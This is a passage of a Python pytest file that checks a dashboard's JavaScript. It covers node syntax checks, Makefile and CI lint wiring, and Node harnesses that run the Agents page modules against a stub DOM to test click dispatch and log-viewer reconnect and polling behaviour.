"""Source-level guards for the Agents page ES modules and the shared state display (#1210).

There is no browser or JS test harness here, so these assert on the shipped source: that every
dashboard script parses, that the Agents page wires its modules and delegated actions without
inline handlers, that its timers go through visibilityAwarePoll at their original cadence, and
that state labels and colors come from `sova/work/state.py` instead of per-page tables. A missing
`node` skips locally but fails under CI, so a runner image without it cannot turn a JS syntax
error into a green build.
"""

from __future__ import annotations

import html
import json
import re
import shutil
import subprocess
import types
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

from sova.adapters.base import Task, TaskState
from sova.supervisor.dependency_graph import DependencyGraph
from sova.work import pr_state
from sova.work import state as work_state
from sova.work.display import COLOR_TOKENS, TASK_ONLY_STATES, WORK_ITEM_STATES, display_payload
from sova.work.state import WorkItemState, state_color, state_label
from tests.conftest import AGENTS_PAGE_JS_DIR, DASHBOARD_DIR, WORK_PAGE_JS_DIR, page_source, restored_default_project
from tests.core_js import (
    CORE_JS_DIR,
    NODE_CORE_JS_READER,
    core_js,
    core_js_paths,
    core_js_source,
    is_core_js,
    require_node,
)

_STATIC = DASHBOARD_DIR / "static"
_TEMPLATES = DASHBOARD_DIR / "templates"
_CORE_JS = core_js_source()
_CORE_INCLUDE = '{% include "_core_scripts.html" %}'

# The shared output helpers end at this comment in core/output.js, so code added after them never leaks into the
# sources below.
_OUTPUT_HELPERS_END = "// end of the agent output helpers"
# The shared output stream helper's source (core/output.js), from the function itself to the end marker.
_OUTPUT_STREAM_JS = _CORE_JS[_CORE_JS.index("function sovaOutputStream(") : _CORE_JS.index(_OUTPUT_HELPERS_END)]


def _js_function(source: str, header: str) -> str:
    """The text of the function declared by *header*, up to its closing brace at the same indent (or none)."""
    start = source.index(header)
    indent = start - (source.rfind("\n", 0, start) + 1)
    return source[start : source.index("\n" + " " * indent + "}\n", start) + 2 + indent]


# The markdown renderers moved from _head.html into core/markdown.js, so they load with the rest of the core.
_CORE_HELPER_CALL = re.compile(
    r"\b(?:escapeHtml|timeAgo|esc|statusBadge|setText|renderSectionError|renderMarkdown|renderMarkdownInline)\("
)
_PAGES_JS = _STATIC / "js" / "pages"
_DISPATCHER_JS = _STATIC / "js" / "components" / "actions.js"
_WORK_TEMPLATE = _TEMPLATES / "work.html"
_WORK_ENTRY = _PAGES_JS / "work" / "index.js"
# The Work page's modules after actions.js, in index.js's init order: (label in its init list, path under
# static/js/pages/). work/priority-picker.js is a helper with no init, like agents/render-utils.js.
_PAGE_MODULE_ENTRIES = [
    ("launch-modal", "agents/launch-modal"),
    ("pr-tracker", "agents/pr-tracker"),
    ("agent-cards", "agents/agent-cards"),
    ("history", "agents/history"),
    ("log-viewer", "agents/log-viewer"),
    ("live-status", "agents/live-status"),
    ("header", "work/header"),
    ("selection", "work/selection"),
    ("work-actions", "work/actions"),
    ("chains", "work/chains"),
    ("drawer", "work/drawer"),
    ("search", "work/search"),
    ("board", "work/board"),
]
_PAGE_MODULES = [path for _label, path in _PAGE_MODULE_ENTRIES]


def _module_source(name: str) -> str:
    """A page module's source: `name` is a path under static/js/pages/, or a bare agents/ module name.

    "actions" reads the shared dispatcher (components/actions.js), which agents/actions.js only re-exports.
    """
    if name in ("actions", "agents/actions"):
        return _DISPATCHER_JS.read_text(encoding="utf-8")
    rel = name if "/" in name else f"agents/{name}"
    return (_PAGES_JS / f"{rel}.js").read_text(encoding="utf-8")


def _all_page_sources() -> dict[str, str]:
    """Every Work page module, keyed by its agents/ stem or by `work/<stem>` for the Work board's modules.

    "actions" is the shared dispatcher itself (components/actions.js), not agents/actions.js, which only re-exports it.
    """
    sources = {p.stem: p.read_text(encoding="utf-8") for p in sorted(AGENTS_PAGE_JS_DIR.glob("*.js"))}
    sources["actions"] = _DISPATCHER_JS.read_text(encoding="utf-8")
    sources.update({f"work/{p.stem}": p.read_text(encoding="utf-8") for p in sorted(WORK_PAGE_JS_DIR.glob("*.js"))})
    return sources


_CLASSIC_SCRIPT_TAG = re.compile(r'<script src="/static/([^"]+\.js)"')


def _scripts() -> list[Path]:
    """The classic scripts, decided as `make lint-js` decides them: a top-level static/*.js, or a file a template
    loads with a plain `<script src="/static/...">`. Minified vendored files are not checked."""
    found = set(_STATIC.glob("*.js"))
    for template in _TEMPLATES.glob("*.html"):
        found |= {_STATIC / rel for rel in _CLASSIC_SCRIPT_TAG.findall(template.read_text(encoding="utf-8"))}
    return sorted(p for p in found if not p.name.endswith(".min.js"))


def _modules() -> list[Path]:
    """Every other file under static/js/: an ES module, loaded by import()."""
    classic = set(_scripts())
    return sorted(p for p in (_STATIC / "js").rglob("*.js") if p not in classic)


def _node_check(path: Path, *, module: bool) -> subprocess.CompletedProcess[str]:
    require_node("node is required to syntax-check the dashboard scripts")
    if module:
        return subprocess.run(
            ["node", "--input-type=module", "--check"],
            input=path.read_text(encoding="utf-8"),
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
    # As a browser parses a classic script (lint-js's NODE_CHECK_SCRIPT): `node --check` would accept an `export`.
    return subprocess.run(
        ["node", "-e", _COMPILE_AS_SCRIPT, str(path)], capture_output=True, text=True, timeout=30, check=False
    )


_COMPILE_AS_SCRIPT = (
    "new (require('vm').Script)(require('fs').readFileSync(process.argv[1], 'utf8'), { filename: process.argv[1] })"
)


class TestDashboardScriptsParse:
    """The same check `make lint-js` runs, so a broken module fails the pytest run CI executes too."""

    @pytest.mark.parametrize("path", _scripts(), ids=lambda p: p.relative_to(_STATIC).as_posix())
    def test_classic_script_parses(self, path: Path) -> None:
        proc = _node_check(path, module=False)
        assert proc.returncode == 0, proc.stderr

    @pytest.mark.parametrize("path", _modules(), ids=lambda p: p.name)
    def test_es_module_parses(self, path: Path) -> None:
        proc = _node_check(path, module=True)
        assert proc.returncode == 0, proc.stderr

    def test_makefile_lint_runs_the_js_check(self) -> None:
        makefile = (DASHBOARD_DIR.parents[1] / "Makefile").read_text(encoding="utf-8")
        assert re.search(r"^lint:.*\blint-js\b", makefile, re.MULTILINE)
        assert "node --input-type=module --check" in makefile
        assert f'NODE_CHECK_SCRIPT := node -e "{_COMPILE_AS_SCRIPT}"' in makefile

    def test_ci_static_checks_job_runs_the_js_check(self) -> None:
        """Without this step a JS syntax error would pass CI whenever the pytest legs skip the node tests."""
        ci = (DASHBOARD_DIR.parents[1] / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
        job = ci[ci.index("  checks:") : ci.index("\n  python-test:")]
        assert "run: make lint-js" in job

    @pytest.mark.parametrize(
        ("rel", "content", "message"),
        [
            pytest.param("static/ok.js", "function (\n", "syntax error", id="top-level-script"),
            pytest.param("static/js/core/ok.js", "function (\n", "syntax error", id="classic-script"),
            pytest.param("static/js/core/ok.js", "export var ok = 1;\n", "syntax error", id="export-in-classic"),
            pytest.param("static/js/pages/agents/ok.js", "function (\n", "syntax error", id="module"),
            # A page folder the target has never heard of: lint-js finds every file under static/js/, so a new
            # static/js/pages/<page>/ folder is checked with no list to update.
            pytest.param("static/js/pages/new_page/index.js", "function (\n", "syntax error", id="new-page-folder"),
            pytest.param(
                "templates/_core_scripts.html",
                '<script src="/static/js/core/ok.js"></script>\n<script src="/static/js/core/gone.js"></script>\n',
                "does not exist",
                id="missing-classic-script",
            ),
            pytest.param(
                "templates/broken.html",
                "<p>{{ title }}</p>\n<script>\nconst x = {{ x|tojson }};\nfunction (\n</script>\n",
                "syntax error",
                id="inline-template-script",
            ),
        ],
    )
    def test_make_lint_js_fails_on_a_syntax_error(self, tmp_path: Path, rel: str, content: str, message: str) -> None:
        """The target itself, run against a throwaway tree, exits non-zero for a bad script or module.

        The clean tree also proves the split: its module uses `export`, which a script check would reject, and the
        template-loaded file is checked as a script, so `export` in it fails.
        A template's inline script is checked too."""
        require_node("node is required to run make lint-js")
        if shutil.which("make") is None:
            pytest.skip("make is required to run make lint-js")
        dashboard = tmp_path / "sova" / "dashboard"
        static = dashboard / "static"
        (static / "js" / "pages" / "agents").mkdir(parents=True)
        (static / "js" / "core").mkdir(parents=True)
        (dashboard / "templates").mkdir(parents=True)
        (static / "ok.js").write_text("var ok = 1;\n", encoding="utf-8")
        (static / "js" / "core" / "ok.js").write_text("var core = 1;\n", encoding="utf-8")
        (static / "js" / "pages" / "agents" / "ok.js").write_text("export var ok = 1;\n", encoding="utf-8")
        (dashboard / "templates" / "_core_scripts.html").write_text(
            '<script src="/static/js/core/ok.js"></script>\n', encoding="utf-8"
        )
        (dashboard / "templates" / "ok.html").write_text(
            "<script>\nvar ok = {{ ok|tojson }};\n</script>\n", encoding="utf-8"
        )
        repo_root = DASHBOARD_DIR.parents[1]
        shutil.copy(repo_root / "Makefile", tmp_path / "Makefile")
        (tmp_path / ".github" / "scripts").mkdir(parents=True)
        shutil.copy(repo_root / ".github" / "scripts" / "lint_inline_js.py", tmp_path / ".github" / "scripts")

        clean = subprocess.run(
            ["make", "lint-js"], cwd=tmp_path, capture_output=True, text=True, timeout=60, check=False
        )
        assert clean.returncode == 0, clean.stdout + clean.stderr

        (dashboard / rel).parent.mkdir(parents=True, exist_ok=True)
        (dashboard / rel).write_text(content, encoding="utf-8")
        failed = subprocess.run(
            ["make", "lint-js"], cwd=tmp_path, capture_output=True, text=True, timeout=60, check=False
        )
        assert failed.returncode != 0
        assert message in failed.stdout + failed.stderr


class TestStaticJsLayout:
    """#1277: static/js/{core,components,pages} holds every dashboard script; core/ is the shared classic layer."""

    def test_no_script_sits_at_the_top_of_static(self) -> None:
        assert sorted(p.name for p in _STATIC.glob("*.js")) == ["d3.min.js"]

    def test_the_classic_scripts_are_the_core_and_the_listed_widgets(self) -> None:
        """A new classic script is a deliberate choice: its top-level names become globals on every page loading it."""
        classic = {p.relative_to(_STATIC / "js").as_posix() for p in _scripts()}
        assert classic == {f"core/{p.name}" for p in CORE_JS_DIR.glob("*.js")} | {
            "components/reconnect-flow.js",
            "components/resource-widget.js",
            "components/provider-status-widget.js",
            "pages/role_editor/role-editor.js",
        }

    def test_every_core_file_is_in_the_load_list_once(self) -> None:
        listed = core_js_paths()
        assert len(listed) == len(set(listed))
        assert set(listed) == set(CORE_JS_DIR.glob("*.js"))
        assert listed[-1].name == "init.js", "init.js starts the page and runs after every other core file"

    @pytest.mark.parametrize("path", sorted(CORE_JS_DIR.glob("*.js")), ids=lambda p: p.name)
    def test_each_core_file_opens_with_what_it_exports(self, path: Path) -> None:
        source = path.read_text(encoding="utf-8")
        assert source.startswith("/* ")
        assert "Exports:" in source[: source.index("*/")]

    def test_no_two_core_files_define_the_same_name(self) -> None:
        """A classic script that declares a name another one has declared silently replaces it."""
        owners: dict[str, list[str]] = {}
        for path in core_js_paths():
            for match in re.finditer(r"^(?:async )?function (\w+)|^var (\w+)", path.read_text(encoding="utf-8"), re.M):
                owners.setdefault(match.group(1) or match.group(2), []).append(path.name)
        assert {name: files for name, files in owners.items() if len(files) > 1} == {}

    def test_the_load_list_comes_before_any_page_script(self) -> None:
        """Page modules and inline scripts call the core globals, so base.html loads the core ahead of all of them."""
        base = (_TEMPLATES / "base.html").read_text(encoding="utf-8")
        core = base.index(_CORE_INCLUDE)
        assert core < base.index('<script type="module">')
        assert core < base.index("{% block scripts %}")
        assert core < base.index("/static/js/components/reconnect-flow.js")

    def test_every_page_with_the_resource_widget_has_the_run_kind_helpers(self) -> None:
        """The widget's popup draws each agent's kind of run with roleColor()/formatRole() (core/run-actions.js), which
        read window.SOVA_DISPLAY: a template that loads the widget must emit both ahead of it."""
        widget = "/static/js/components/resource-widget.js"
        pages = [path for path in _TEMPLATES.glob("*.html") if widget in path.read_text(encoding="utf-8")]
        assert pages, "the premise: some template loads the widget"
        for path in pages:
            source = path.read_text(encoding="utf-8")
            assert _CORE_INCLUDE in source, path.name
            assert "window.SOVA_DISPLAY = {{ display_json() }};" in source, path.name
            assert source.index(_CORE_INCLUDE) < source.index(widget), path.name
        assert "/static/js/core/run-actions.js" in (_TEMPLATES / "_core_scripts.html").read_text(encoding="utf-8")


# Imports every page module, runs each init() against a stub DOM, then drives the delegated
# click dispatcher. Catches what the syntax check cannot: a circular import read before it is
# initialised, an init() that dereferences something missing, a handler name that never registered.
_SMOKE_HARNESS = (
    r"""
import { pathToFileURL } from 'node:url';
import fs from 'node:fs';
import path from 'node:path';

const [, , staticDir, ...pages] = process.argv;
const failures = [];
const clickListeners = [];
const docListeners = [];

function el() {
  const target = function () {};
  return new Proxy(target, {
    get(t, p) {
      if (p === 'classList') return { add() {}, remove() {}, toggle() {}, contains: () => false };
      if (p === 'style' || p === 'dataset') return {};
      if (p === 'children' || p === 'childNodes') return [];
      if (p === 'value') return '';
      if (p === 'matches') return () => false;
      if (p === 'closest') return () => null;
      if (p === 'querySelectorAll') return () => [];
      if (p === 'addEventListener') return () => {};
      if (typeof p === 'symbol') return undefined;
      return () => el();
    },
    set() { return true; },
  });
}

const store = () => ({ getItem: () => null, setItem() {}, removeItem() {} });
globalThis.window = globalThis;
globalThis.addEventListener = () => {};
globalThis.removeEventListener = () => {};
globalThis.localStorage = store();
globalThis.sessionStorage = store();
globalThis.fetch = () => Promise.reject(new Error('offline'));
globalThis.document = {
  hidden: false,
  getElementById: () => el(),
  querySelector: () => null,
  querySelectorAll: () => [],
  createElement: () => el(),
  addEventListener: (type, fn) => docListeners.push([type, fn]),
  removeEventListener() {},
  body: {
    addEventListener: (type, fn) => clickListeners.push([type, fn]),
    classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
  },
};

// Core globals: parse their top-level names with the real escapeHtml, everything else a no-op.
const appSrc = readCoreJs(fs, path, staticDir);
const names = [...appSrc.matchAll(/^(?:async )?function (\w+)|^(?:var|let|const) (\w+)/gm)].map(m => m[1] || m[2]);
for (const n of names) if (!(n in globalThis)) globalThis[n] = () => '';
const start = appSrc.indexOf('function escapeHtml(');
new Function(appSrc.slice(start, appSrc.indexOf('\n}\n', start) + 2) + '; globalThis.escapeHtml = escapeHtml;')();
globalThis.visibilityAwarePoll = (fn, ms) => { globalThis.__polls.push([fn.name, ms]); return { id: null }; };
globalThis.__polls = [];
globalThis.createSovaStatusChannel = () => ({ stop() {} });
globalThis.apiUrl = (p) => '/api' + p;

const dir = path.join(staticDir, 'js', 'pages');
const order = ['agents/actions', ...pages];
const mods = {};
for (const name of order) {
  try { mods[name] = await import(pathToFileURL(path.join(dir, name + '.js')).href); }
  catch (e) { failures.push(`import ${name}: ${e.stack}`); }
}
for (const name of order) {
  try { mods[name] && mods[name].init(); }
  catch (e) { failures.push(`init ${name}: ${e.stack}`); }
}

// Drive the delegated dispatcher the way a click on rendered markup would.
function click(action, args) {
  const attrs = { 'data-action': action, 'data-args': args === undefined ? null : JSON.stringify(args) };
  const node = { getAttribute: (n) => attrs[n] ?? null };
  const event = { target: { closest: () => node }, stopPropagation() {} };
  for (const [type, fn] of clickListeners) if (type === 'click') fn(event);
}
const clicks = [['toggle-pr-tracker'], ['set-pr-filter', ['mine']], ['switch-tab', ['failed']], ['work-toggle-hidden'],
  ['work-toggle-group', ['human']], ['work-select', [42]], ['history-next'], ['stop'], ['hide-launch-modal'],
  ['toggle-pr-group', ['open']]];
for (const [action, args] of clicks) {
  try { click(action, args); } catch (e) { failures.push(`click ${action}: ${e.stack}`); }
}
// A data-action named like an Object.prototype member must read as unregistered, never run that builtin.
const warnings = [];
console.warn = (...a) => warnings.push(a.map(String).join(' '));
for (const name of ['constructor', 'toString', 'hasOwnProperty', '__proto__']) {
  try { click(name); } catch (e) { failures.push(`click ${name}: ${e.stack}`); }
}
if (warnings.length !== 4) failures.push(`expected 4 unregistered-action warnings, got ${warnings.length}`);
// Malformed data-args must be reported and dropped, never thrown out of the body listener.
const errors = [];
console.error = (...a) => errors.push(a.map(String).join(' '));
try {
  const node = { getAttribute: (n) => ({ 'data-action': 'stop', 'data-args': '{not json' })[n] ?? null };
  const event = { target: { closest: () => node }, stopPropagation() { failures.push('handler ran on bad args'); } };
  for (const [type, fn] of clickListeners) if (type === 'click') fn(event);
} catch (e) { failures.push(`malformed data-args threw: ${e.stack}`); }
if (errors.length !== 1) failures.push(`expected one console.error for bad data-args, got ${errors.length}`);
process.stdout.write(JSON.stringify({ failures, polls: globalThis.__polls, bodyClick: clickListeners.length }));
"""
    + NODE_CORE_JS_READER
)


class TestAgentsModulesRunUnderNode:
    @pytest.mark.parametrize("pages", [_PAGE_MODULES, _PAGE_MODULES[::-1]], ids=["declared", "reversed"])
    def test_modules_import_and_init_against_a_stub_dom(self, tmp_path: Path, pages: list[str]) -> None:
        """Import order must not matter: the modules import each other in cycles, so one that read an
        imported binding at its top level would work in one order and crash or read undefined in another."""
        require_node("node is required to run the dashboard page modules")
        script = tmp_path / "smoke.mjs"
        script.write_text(_SMOKE_HARNESS, encoding="utf-8")
        proc = subprocess.run(
            ["node", str(script), str(_STATIC), *pages],
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
        assert proc.returncode == 0, proc.stderr
        result = json.loads(proc.stdout)
        assert result["failures"] == []
        assert result["bodyClick"] == 1, "actions.init() must attach exactly one delegated click listener"
        assert len(result["polls"]) == 5


# Drives the log viewer through hide, show and reconnect with a fake EventSource, to prove that a line
# the agent writes while the backfill is in flight is shown exactly once and in order.
_LOG_HARNESS_PRELUDE = (
    r"""
import { pathToFileURL } from 'node:url';
import fs from 'node:fs';
import path from 'node:path';

const [, , staticDir] = process.argv;
const docListeners = [];
const proxy = () => new Proxy(function () {}, {
  get(t, p) {
    if (p === 'classList') return { add() {}, remove() {}, toggle() {}, contains: () => false };
    if (p === 'style' || p === 'dataset') return {};
    if (p === 'children' || p === 'childNodes') return [];
    if (p === 'value') return '';
    if (p === 'querySelectorAll') return () => [];
    if (p === 'addEventListener') return () => {};
    if (typeof p === 'symbol') return undefined;
    return () => proxy();
  },
  set() { return true; },
});

class FakeEventSource {
  static all = [];
  constructor(url) { this.url = url; this.closed = false; this.handlers = {}; FakeEventSource.all.push(this); }
  addEventListener(type, fn) { (this.handlers[type] ||= []).push(fn); }
  close() { this.closed = true; }
  emit(type, data) { for (const fn of this.handlers[type] || []) fn({ data }); }
}

// A pane that records what sovaOutputRenderer() inserts. Every block of lines is a child <details> with its own body
// and counters, as in the real DOM: pane.lastElementChild is the block, whose querySelector() hands back its parts and
// whose open property and classList the renderer toggles when it folds.
class FakePane {
  constructor() {
    this.chunks = []; this.classes = new Set(); this.lastElementChild = null;
    this.scrollTop = 0; this.scrollHeight = 0; this.clears = 0;
  }
  get classList() {
    return {
      add: (c) => this.classes.add(c), remove: (c) => this.classes.delete(c), toggle() {},
      contains: (c) => this.classes.has(c),
    };
  }
  set textContent(_v) { this.chunks = []; this.lastElementChild = null; this.clears++; }
  insertAdjacentHTML(_pos, html) {
    if (!html.startsWith('<details')) { this.chunks.push(html); return; }
    const fold = { body: new FakePane(), count: { textContent: '' }, last: { textContent: '' }, classes: new Set() };
    const part = (sel) => (sel.includes('body') ? fold.body : sel.includes('count') ? fold.count : fold.last);
    fold.el = { querySelector: part, open: true, classList: { add: (c) => fold.classes.add(c) } };
    this.chunks.push(fold);
    this.lastElementChild = fold.el;
  }
  get html() {
    const draw = (c) => (typeof c === 'string' ? c : '[fold ' + c.count.textContent + ' ' + c.body.html + ']');
    return this.chunks.map(draw).join('');
  }
  get folds() { return this.chunks.filter((c) => typeof c !== 'string'); }
}
const content = new FakePane();
const viewer = { classList: { add() {}, remove() {}, toggle() {}, contains: () => false } };
const doc = {
  hidden: false,
  // No tab strip unless a scenario sets globalThis.__logTabs: with none rendered updateLogTabs() returns early.
  getElementById: (id) => {
    if (id === 'log-content') return content;
    if (id === 'log-viewer') return viewer;
    return id === 'log-tabs' ? (globalThis.__logTabs || null) : proxy();
  },
  querySelector: () => null, querySelectorAll: () => [], createElement: () => proxy(),
  addEventListener: (type, fn) => docListeners.push([type, fn]),
  removeEventListener: (type, fn) => {
    const i = docListeners.findIndex(([t, f]) => t === type && f === fn);
    if (i >= 0) docListeners.splice(i, 1);
  },
  body: { addEventListener() {} },
};
globalThis.window = globalThis;
globalThis.document = doc;
globalThis.EventSource = FakeEventSource;
globalThis.localStorage = { getItem: () => null, setItem() {}, removeItem() {} };
globalThis.sessionStorage = globalThis.localStorage;
globalThis.addEventListener = () => {};
globalThis.fetch = () => Promise.reject(new Error('offline'));

const appSrc = readCoreJs(fs, path, staticDir);
const names = [...appSrc.matchAll(/^(?:async )?function (\w+)|^(?:var|let|const) (\w+)/gm)].map(m => m[1] || m[2]);
for (const n of names) if (!(n in globalThis)) globalThis[n] = () => '';
const start = appSrc.indexOf('function escapeHtml(');
new Function(appSrc.slice(start, appSrc.indexOf('\n}\n', start) + 2) + '; globalThis.escapeHtml = escapeHtml;')();
const renderStart = appSrc.indexOf('function renderIfChanged(');
new Function(appSrc.slice(renderStart, appSrc.indexOf('\n}\n', renderStart) + 2)
  + '; globalThis.renderIfChanged = renderIfChanged;')();
globalThis.visibilityAwarePoll = () => ({ id: null });
globalThis.createSovaStatusChannel = () => ({ stop() {} });
globalThis.apiUrl = (p) => '/api' + p;
// The real shared output helpers: the terminal set, the finished-run rule and the renderer/stream block.
globalThis._STATUS_TERMINAL = new Function('return ' + /^var _STATUS_TERMINAL = (.*);$/m.exec(appSrc)[1])();
// A renamed marker must fail loudly here, not slice the wrong range and surface as a confusing ReferenceError.
const mustFind = (marker, from = 0) => {
  const i = appSrc.indexOf(marker, from);
  if (i < 0) throw new Error('core marker not found: ' + marker);
  return i;
};
const finishedStart = mustFind('function sovaOutputFinished(');
(0, eval)(appSrc.slice(finishedStart, mustFind('\n}\n', finishedStart) + 2)
  + appSrc.slice(mustFind('var _OUTPUT_POLL_BASE_MS'), mustFind('// end of the agent output helpers')));

globalThis.__onFetch = () => Promise.reject(new Error('offline'));
globalThis.fetchAPI = (url, opts) => globalThis.__onFetch(url, opts);
const dir = path.join(staticDir, 'js', 'pages', 'agents');
const load = (n) => import(pathToFileURL(path.join(dir, n + '.js')).href);
await load('actions');
const viewerModule = await load('log-viewer');
for (const n of ['launch-modal', 'pr-tracker', 'agent-cards', 'history', 'live-status']) {
  await load(n);
}
viewerModule.init();

const fire = () => docListeners.filter(([t]) => t === 'visibilitychange').forEach(([, fn]) => fn());
const tick = () => new Promise((resolve) => setTimeout(resolve, 0));
// A row's text with any chip or badge markup stripped, so a tool call reads "Bash cmd 0" (its chip and argument).
const textsOf = (pane) => [...pane.html.matchAll(/<span class="out-text">([\s\S]*?)<\/span><\/div>/g)]
  .map(m => m[1].replace(/<[^>]*>/g, ''));
const texts = () => textsOf(content);
// Opens run 7's logs and lets the first-open backfill (an empty run) land, so the viewer streams live. The
// helper answers that one backfill itself, then restores the scenario's own fetch handler.
async function openRunLive() {
  const previous = globalThis.__onFetch;
  globalThis.__onFetch = (url) => (url.includes('/output?since=0')
    ? Promise.resolve({ lines: [], total: 0, seq: 0 })
    : previous(url));
  viewerModule._autoOpenLogsIfIdle(7);
  FakeEventSource.all[0].emit('connected', '{"seq": 0}');
  await tick(); await tick();
  globalThis.__onFetch = previous;
}
const out = {};
"""
    + NODE_CORE_JS_READER
)

_LOG_RESUME_SCENARIO = r"""
let release;
const backfill = new Promise((resolve) => { release = resolve; });
const backfillUrls = [];
globalThis.__onFetch = (url) => {
  if (url.includes('/output?since=0')) { backfillUrls.push(url); return backfill; }
  return Promise.reject(new Error('offline'));
};



await openRunLive();
FakeEventSource.all[0].emit('output', 'live-1');
out.before = texts();

doc.hidden = true; fire();
out.closedOnHide = FakeEventSource.all[0].closed;

doc.hidden = false; fire();
const resumed = FakeEventSource.all[1];
out.reconnected = FakeEventSource.all.length === 2 && !resumed.closed;
out.backfillBeforeConnected = backfillUrls.length;
resumed.emit('connected', '{}');
await tick();
out.backfillAfterConnected = backfillUrls.length;
resumed.emit('output', 'l3');
resumed.emit('output', 'l4');
out.heldWhileInFlight = texts();
release({ lines: ['l1', 'l2', 'l3'], total: 3 });
await tick(); await tick();
out.afterBackfill = texts();
resumed.emit('output', 'l5');
out.afterLive = texts();
process.stdout.write(JSON.stringify(out));
"""

_LOG_EMPTY_TABS_SCENARIO = r"""
globalThis.__logTabs = { innerHTML: '<button>stale tab</button>' };
globalThis.__onFetch = (url) => Promise.reject(new Error('offline'));
viewerModule._autoOpenLogsIfIdle(7);
// No agent is active (the opened run finished): the strip clears, the log the user opened stays.
viewerModule.updateLogTabs([]);
out.openRun = viewerModule.getActiveLogRunId();
out.tabs = globalThis.__logTabs.innerHTML;
// The open viewer keeps timers and a stream alive: end the script once the result is flushed.
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""

_LOG_TRUNCATED_TABS_SCENARIO = r"""
globalThis.__logTabs = { innerHTML: '' };
const cardsModule = await load('agent-cards');
const active = (truncated) => ({
  agents: [{ run_id: 7, status: 'running', role: 'developer', issue: 1 }], completed: [], truncated,
});
globalThis.__onFetch = (url) => (url.includes('/agents/active') ? Promise.resolve(active(true))
  : Promise.reject(new Error('offline')));
await cardsModule.loadAgents();
out.cut = globalThis.__logTabs.innerHTML;
globalThis.__onFetch = (url) => (url.includes('/agents/active') ? Promise.resolve(active(false))
  : Promise.reject(new Error('offline')));
await cardsModule.loadAgents();
out.whole = globalThis.__logTabs.innerHTML;
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""

_LOG_POLL_SCENARIO = r"""
const pending = [];
globalThis.__onFetch = (url) => {
  if (!url.includes('/output?since=')) return Promise.reject(new Error('offline'));
  return new Promise((resolve) => pending.push(resolve));
};

// An SSE failure falls back to polling; poll 1 is then in flight when the tab is hidden and shown again.
viewerModule._autoOpenLogsIfIdle(7);
FakeEventSource.all[0].onerror();
out.firstPollInFlight = pending.length;
doc.hidden = true; fire();
doc.hidden = false; fire();
out.secondPollInFlight = pending.length;
pending[0]({ lines: ['a'], total: 1 });
await tick();
out.afterStalePoll = texts();
pending[1]({ lines: ['a'], total: 1 });
await tick();
out.afterCurrentPoll = texts();
out.chainsRescheduled = pending.length;
process.stdout.write(JSON.stringify(out));
"""


# The log viewer opens a run that is also in the active list (every tab-strip repaint calls ensure() for it): the
# stream is opened once, by start(), not by ensure() first and then again by start().
_LOG_OPEN_ACTIVE_RUN_SCENARIO = r"""
globalThis.__logTabs = { innerHTML: '' };
const fetches = [];
globalThis.__onFetch = (url) => {
  fetches.push(url);
  if (url.includes('/agents/active')) {
    return Promise.resolve({ agents: [{ run_id: 7, status: 'running', role: 'developer', issue: 1 }], completed: [] });
  }
  return Promise.resolve({ lines: [], times: [], total: 0, seq: 0 });
};
const agentCards = await load('agent-cards');
await agentCards.loadAgents();
await tick();
out.sourcesBeforeOpen = FakeEventSource.all.length;
viewerModule._autoOpenLogsIfIdle(7);
await tick();
out.sources = FakeEventSource.all.length;
out.sourceUrls = FakeEventSource.all.map((es) => es.url);
out.closedSources = FakeEventSource.all.filter((es) => es.closed).length;
out.outputFetches = fetches.filter((u) => u.includes('/output')).length;
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""

# A run whose stream failed over to polling is told by the tab strip that it finished: the next poll is the last.
_LOG_STATUS_CHANGE_SCENARIO = r"""
const realSetTimeout = setTimeout;
const settle = () => new Promise((resolve) => realSetTimeout(resolve, 0));
const timers = [];
globalThis.setTimeout = (fn, ms) => { timers.push({ fn, ms }); return timers.length; };
globalThis.clearTimeout = () => {};
globalThis.__logTabs = { innerHTML: '' };
const fetches = [];
globalThis.__onFetch = (url) => {
  fetches.push(url);
  return Promise.resolve({ lines: [], times: [], total: 0, seq: 0 });
};
const agent = (status) => ({ run_id: 7, status, role: 'developer', issue: 1 });
viewerModule._autoOpenLogsIfIdle(7);
FakeEventSource.all[0].onerror();
await settle(); await settle();
// Still running: the chain carries on after its next read.
viewerModule.updateLogTabs([agent('running')]);
let before = timers.length;
timers[timers.length - 1].fn();
await settle(); await settle();
out.rescheduledWhileRunning = timers.length - before;
// The run finished: the next read is the last one.
viewerModule.updateLogTabs([agent('done')]);
before = timers.length;
const fetchesBefore = fetches.length;
timers[timers.length - 1].fn();
await settle(); await settle();
out.rescheduledAfterDone = timers.length - before;
out.lastReads = fetches.length - fetchesBefore;
out.newSources = FakeEventSource.all.length;
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""


# The reconnect's three less usual endings. In each, the viewer opens run 7, the tab is hidden and shown, and the
# resumed stream (FakeEventSource.all[1]) says it is subscribed while the backfill fetch is still in flight.
_LOG_EXACT_OVERLAP_SCENARIO = r"""
let release;
globalThis.__onFetch = (url) => {
  if (url.includes('/output?since=0')) return new Promise((resolve) => { release = resolve; });
  return Promise.reject(new Error('offline'));
};

await openRunLive();
doc.hidden = true; fire();
doc.hidden = false; fire();
const resumed = FakeEventSource.all[1];
// Two lines were buffered when the stream subscribed; the snapshot, read later, holds four. The last two
// snapshot lines are therefore also in the stream, and the stream's third line is genuinely new, even
// though all three read "dot".
resumed.emit('connected', '{"seq": 2}');
await tick();
resumed.emit('output', 'dot'); resumed.emit('output', 'dot'); resumed.emit('output', 'dot');
release({ lines: ['p', 'dot', 'dot', 'dot'], total: 4, seq: 4 });
await tick(); await tick();
out.afterBackfill = texts();
process.stdout.write(JSON.stringify(out));
"""

_LOG_DONE_DURING_BACKFILL_SCENARIO = r"""
let release;
globalThis.__onFetch = (url) => {
  if (url.includes('/output?since=0')) return new Promise((resolve) => { release = resolve; });
  return Promise.reject(new Error('offline'));
};

await openRunLive();
doc.hidden = true; fire();
doc.hidden = false; fire();
const resumed = FakeEventSource.all[1];
resumed.emit('connected', '{}');
await tick();
// From here timers are recorded, so a poll chain that is never ended shows up as a pending timer.
const realSetTimeout = setTimeout;
const timers = [];
globalThis.setTimeout = (fn, ms) => { timers.push({ fn, ms }); return timers.length; };
const realClearTimeout = clearTimeout;
globalThis.clearTimeout = (id) => { if (typeof id === 'object') realClearTimeout(id); };
